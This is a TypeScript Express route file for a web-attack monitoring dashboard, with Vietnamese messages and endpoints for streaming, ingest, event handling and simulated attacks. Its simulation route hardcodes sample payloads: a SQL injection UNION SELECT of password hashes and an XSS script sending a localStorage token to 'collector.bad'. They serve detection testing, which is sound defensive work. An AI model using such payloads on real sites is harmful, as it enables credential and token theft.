import type { Request, Response } from 'express';
import type { RouteContext } from './types.ts';
import type { AttackEvent, AttackType } from '../../src/types.ts';
import { FASTAPI_BACKEND_URL, resolveTrustedIp } from '../config.ts';
import { asyncHandler, requireAdmin, requireAnalyst, requireAuth, safePathSegment } from '../rbac.ts';
import { broadcast, MAX_SSE_CLIENTS, safeSseWrite, sseClients } from '../sse.ts';
import {
  applyBlockIp,
  computeSnapshot,
  expireBlockedIps,
  generateUniqueId,
  ingestDetection,
  isWhitelisted,
  saveState,
  sha256,
  state,
} from '../simulation.ts';

export function registerEventRoutes(ctx: RouteContext): void {
  const { app } = ctx;
  app.post('/api/mode', ...requireAdmin, asyncHandler(async (req: Request, res: Response) => {
    const { mode } = req.body as { mode?: 'simulation' | 'fastapi' };
    if (mode === 'fastapi' && !FASTAPI_BACKEND_URL) {
      res.status(400).json({ error: 'Chưa cấu hình FASTAPI_BACKEND_URL trên máy chủ.' });
      return;
    }
    if (mode === 'fastapi' || mode === 'simulation') {
      ctx.setActiveDataMode(mode);
      if (mode === 'simulation') {
        ctx.stopFastApiWsBridge();
      } else if (sseClients.size > 0) {
        void ctx.ensureFastApiWsBridge();
      }
    }
    const snapshot = await ctx.resolveCurrentSnapshot(ctx.getActingUser(req));
    broadcast('snapshot', snapshot);
    res.json({ ok: true, mode: ctx.getActiveDataMode(), snapshot });
  }));

  app.get('/api/snapshot', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    expireBlockedIps();
    res.json(await ctx.resolveCurrentSnapshot(ctx.getActingUser(req)));
  }));

  app.get('/api/stream', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    if (sseClients.size >= MAX_SSE_CLIENTS) {
      res.status(503).json({ error: 'Đã đạt giới hạn kết nối stream trực tiếp.' });
      return;
    }
    res.setHeader('Content-Type', 'text/event-stream');
    res.setHeader('Cache-Control', 'no-cache');
    res.setHeader('Connection', 'keep-alive');
    res.flushHeaders();

    sseClients.add(res);
    if (ctx.getActiveDataMode() === 'fastapi' && FASTAPI_BACKEND_URL) {
      void ctx.ensureFastApiWsBridge();
    }
    try {
      const initial = await ctx.resolveCurrentSnapshot(ctx.getActingUser(req));
      safeSseWrite(res, `event: snapshot\ndata: ${JSON.stringify(initial)}\n\n`);
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Backend không khả dụng.';
      safeSseWrite(res, `event: backend_error\ndata: ${JSON.stringify({ error: msg, backendUnavailable: true })}\n\n`);
    }

    const keepAlive = setInterval(() => {
      if (!safeSseWrite(res, ': keepalive\n\n')) {
        clearInterval(keepAlive);
        sseClients.delete(res);
        if (sseClients.size === 0) {
          ctx.stopFastApiWsBridge();
        }
      }
    }, 20_000);

    req.on('close', () => {
      clearInterval(keepAlive);
      sseClients.delete(res);
      if (sseClients.size === 0) {
        ctx.stopFastApiWsBridge();
      }
    });
  }));

  app.post('/api/ingest', ...requireAdmin, asyncHandler(async (req: Request, res: Response) => {
    const { method, endpoint, payload } = req.body as {
      method?: string;
      endpoint?: string;
      payload?: string;
    };
    if (!endpoint || !payload) {
      res.status(400).json({ error: 'Thiếu trường bắt buộc: endpoint hoặc payload.' });
      return;
    }
    const actingUser = ctx.getActingUser(req);
    const trustedIp = resolveTrustedIp(req);
    if (ctx.getActiveDataMode() === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await ctx.callFastApi('/api/v1/ingest', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'X-Forwarded-For': trustedIp,
            'X-Real-IP': trustedIp,
          },
          body: JSON.stringify({
            method: String(method || 'POST').toUpperCase(),
            endpoint: String(endpoint).trim(),
            payload: String(payload),
            origin: 'Dashboard Live Ingest',
          }),
        }, actingUser);
        const json = await resp.json();
        const snapshot = await ctx.resolveCurrentSnapshot(actingUser);
        if (resp.ok) {
          broadcast('snapshot', snapshot);
        }
        res.status(resp.status).json({ ...json, snapshot });
        return;
      } catch {
        res.status(503).json({ error: 'Backend không khả dụng – không kết nối được FastAPI backend.', backendUnavailable: true });
        return;
      }
    }

    const result = ingestDetection({
      sourceIp: trustedIp,
      method: String(method || 'POST').toUpperCase(),
      endpoint: String(endpoint).trim(),
      payload: String(payload),
      isSimulated: false,
    });
    res.json({
      detected: Boolean(result.event),
      event: result.event,
      blockNote: result.blockNote,
      snapshot: computeSnapshot(),
    });
  }));

  app.post('/api/simulate', ...requireAdmin, (req: Request, res: Response) => {
    if (ctx.getActiveDataMode() === 'fastapi' && FASTAPI_BACKEND_URL) {
      res.status(400).json({
        error: 'Không thể chạy kịch bản mô phỏng khi đang kết nối FastAPI Live. Hãy chuyển về Chế độ Mô phỏng để thử nghiệm.',
      });
      return;
    }
    const { scenario, sourceIp } = req.body as { scenario?: string; sourceIp?: string };
    const ip = (sourceIp || '').trim();

    if (scenario === 'sqli') {
      const targetIp = ip || `194.26.135.${Math.floor(20 + Math.random() * 200)}`;
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'BG · Mô phỏng tấn công',
        method: 'GET',
        endpoint: '/api/v1/orders?id=104',
        payload: "id=104' UNION SELECT id, email, password_hash FROM accounts--",
        forcedType: 'SQLi',
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'xss') {
      const targetIp = ip || `172.104.48.${Math.floor(15 + Math.random() * 210)}`;
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'SG · Mô phỏng tấn công',
        method: 'POST',
        endpoint: '/api/v1/feedback',
        payload: '{"message":"<script>fetch(\'https://collector.bad/steal?t=\'+localStorage.token)</script>"}',
        forcedType: 'XSS',
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'bruteforce') {
      const targetIp = ip || `185.156.73.${Math.floor(10 + Math.random() * 220)}`;
      const bfRule = state.rules.find((r) => r.id === 'RULE-BF-01');
      const burst = Math.max(16, (bfRule?.thresholdValue ?? 10) + 6);
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'RO · Mô phỏng tấn công',
        method: 'POST',
        endpoint: '/api/v1/auth/login',
        payload: `{"username":"root","password":"[REDACTED]","attempts_in_60s":${burst}}`,
        forcedType: 'Brute-force',
        burstCount: burst,
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'ddos') {
      const targetIp = ip || `95.214.55.${Math.floor(10 + Math.random() * 220)}`;
      const ddosRule = state.rules.find((r) => r.id === 'RULE-DDOS-01');
      const burst = Math.max(214, (ddosRule?.thresholdValue ?? 120) + 40);
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'PL · Botnet mô phỏng',
        method: 'GET',
        endpoint: '/api/v1/catalog/search',
        payload: `burst_rate=${burst} req/10s · syn_flood=false · ua=curl/8.5`,
        forcedType: 'DDoS',
        burstCount: burst,
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'fim_tamper') {
      const fimRule = state.rules.find((r) => r.id === 'RULE-FIM-01');
      const targetFile =
        state.fimFiles.find((f) => f.status === 'Verified') || state.fimFiles[0];
      targetFile.currentSha256 = sha256(`tampered-${Date.now()}-${targetFile.path}`);
      targetFile.status = 'Modified';
      targetFile.lastChecked = new Date().toISOString();
      targetFile.changedBy = 'uid=33 (unauthorized-shell)';

      const existingEventIds = new Set(state.events.map((e) => e.id));
      const fimEvent: AttackEvent = {
        id: generateUniqueId('EVT', existingEventIds),
        timestamp: new Date().toISOString(),
        sourceIp: '10.0.4.15',
        origin: 'Mô phỏng · app-node-01',
        method: 'FS_WRITE',
        endpoint: targetFile.path,
        attackType: 'FIM',
        severity: fimRule?.severity || 'Critical',
        ruleId: fimRule?.id || 'RULE-FIM-01',
        ruleName: fimRule?.name || 'Sai lệch mã băm SHA-256 tệp nhạy cảm',
        payload: `baseline=${targetFile.baselineSha256.slice(0, 16)}... != current=${targetFile.currentSha256.slice(0, 16)}...`,
        matchedPattern: 'SHA256_MISMATCH',
        status: 'Logged',
        autoBlocked: false,
        isSimulated: true,
      };
      state.events.unshift(fimEvent);
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({ ok: true, scenario, event: fimEvent, snapshot: computeSnapshot() });
      return;
    }

    res.status(400).json({ error: 'Kịch bản mô phỏng không hợp lệ.' });
  });

  app.patch('/api/events/:id', ...requireAnalyst, asyncHandler(async (req: Request, res: Response) => {
    const id = safePathSegment(req.params.id);
    if (!id) {
      res.status(400).json({ error: 'Mã sự kiện không hợp lệ.' });
      return;
    }
    const { action } = req.body as { action?: 'acknowledge' | 'block_ip' };
    const actingUser = ctx.getActingUser(req);

    if (action === 'block_ip' && actingUser?.role !== 'admin') {
      res.status(403).json({ error: 'Chỉ vai trò admin mới được phép chặn IP.' });
      return;
    }

    if (ctx.getActiveDataMode() === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await ctx.callFastApi(`/api/v1/events/${encodeURIComponent(id)}`, {
          method: 'PATCH',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ action }),
        }, actingUser);
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string; [k: string]: unknown };
        const snapshot = await ctx.resolveCurrentSnapshot(actingUser);
        if (resp.ok && data.ok !== false) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          ok: resp.ok && data.ok !== false,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(503).json({ error: 'Backend không khả dụng – không kết nối được FastAPI backend.', backendUnavailable: true });
        return;
      }
    }

    const event = state.events.find((e) => e.id === id);
    if (!event) {
      res.status(404).json({ error: 'Không tìm thấy sự kiện.' });
      return;
    }

    if (action === 'acknowledge') {
      event.status = 'Acknowledged';
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({ ok: true, event, snapshot: computeSnapshot() });
      return;
    }

    if (action === 'block_ip') {
      const result = applyBlockIp({
        ip: event.sourceIp,
        reason: `Chặn từ sự kiện ${event.id}: ${event.attackType}`,
        triggerType: 'Manual',
        attackType: event.attackType,
        layer: event.attackType === 'DDoS' ? 'Firewall iptables' : 'WAF Nginx',
        ttlMinutes: 60,
      });
      if (result.blocked) {
        event.status = 'Blocked';
        event.autoBlocked = true;
      }
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({
        ok: result.blocked,
        message: result.skippedReason,
        event,
        snapshot: computeSnapshot(),
      });
      return;
    }

    res.status(400).json({ error: 'Hành động không hợp lệ.' });
  }));


}
